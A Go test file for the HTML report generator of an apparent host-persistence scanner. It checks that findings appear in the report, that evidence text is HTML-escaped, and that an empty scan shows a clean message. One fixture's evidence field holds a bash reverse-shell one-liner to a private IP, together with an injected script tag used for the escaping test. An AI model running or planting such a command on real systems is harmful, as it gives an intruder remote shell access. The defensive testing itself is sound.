/*
html_test.go
*/

package report

import (
	"strings"
	"testing"
	"time"

	"sentinel/pkg/types"
)

func sampleResult() types.ScanResult {
	findings := []types.Finding{
		{
			Scanner:  "cron",
			Severity: types.SeverityCritical,
			Title:    "Reverse shell pattern",
			Path:     "/etc/cron.d/evil",
			Evidence: "bash -i >& /dev/tcp/10.0.0.1/4444 <script>x</script>",
			MITRE:    "T1053.003",
			Hash:     "deadbeef",
		},
		{
			Scanner:  "motd",
			Severity: types.SeverityMedium,
			Title:    "World-writable MOTD script",
			Path:     "/etc/update-motd.d/00-header",
			MITRE:    "T1546",
		},
	}
	return types.ScanResult{
		Version:    "1.0.0",
		ScanTime:   time.Now(),
		Hostname:   "web-01",
		Findings:   findings,
		Summary:    types.Tally(findings),
		DurationMs: 42,
	}
}

func TestRenderHTML_ContainsFindings(t *testing.T) {
	data, err := RenderHTML(sampleResult())
	if err != nil {
		t.Fatalf("RenderHTML: %v", err)
	}
	html := string(data)

	for _, want := range []string{
		"<!DOCTYPE html>",
		"Reverse shell pattern",
		"/etc/cron.d/evil",
		"CRITICAL",
		"web-01",
		"sha256:deadbeef",
		"T1053.003",
	} {
		if !strings.Contains(html, want) {
			t.Errorf("HTML report missing %q", want)
		}
	}
}

func TestRenderHTML_EscapesEvidence(t *testing.T) {
	data, err := RenderHTML(sampleResult())
	if err != nil {
		t.Fatalf("RenderHTML: %v", err)
	}
	html := string(data)

	// html/template must escape the injected <script> so it cannot execute
	if strings.Contains(html, "<script>x</script>") {
		t.Error("evidence was not HTML-escaped (XSS risk in report)")
	}
	if !strings.Contains(html, "&lt;script&gt;") {
		t.Error("expected escaped &lt;script&gt; in output")
	}
}

func TestRenderHTML_Empty(t *testing.T) {
	result := types.ScanResult{
		Version: "1.0.0", Hostname: "host", ScanTime: time.Now(),
	}
	data, err := RenderHTML(result)
	if err != nil {
		t.Fatalf("RenderHTML: %v", err)
	}
	if !strings.Contains(string(data), "No persistence indicators found.") {
		t.Error("empty report should show the clean message")
	}
}
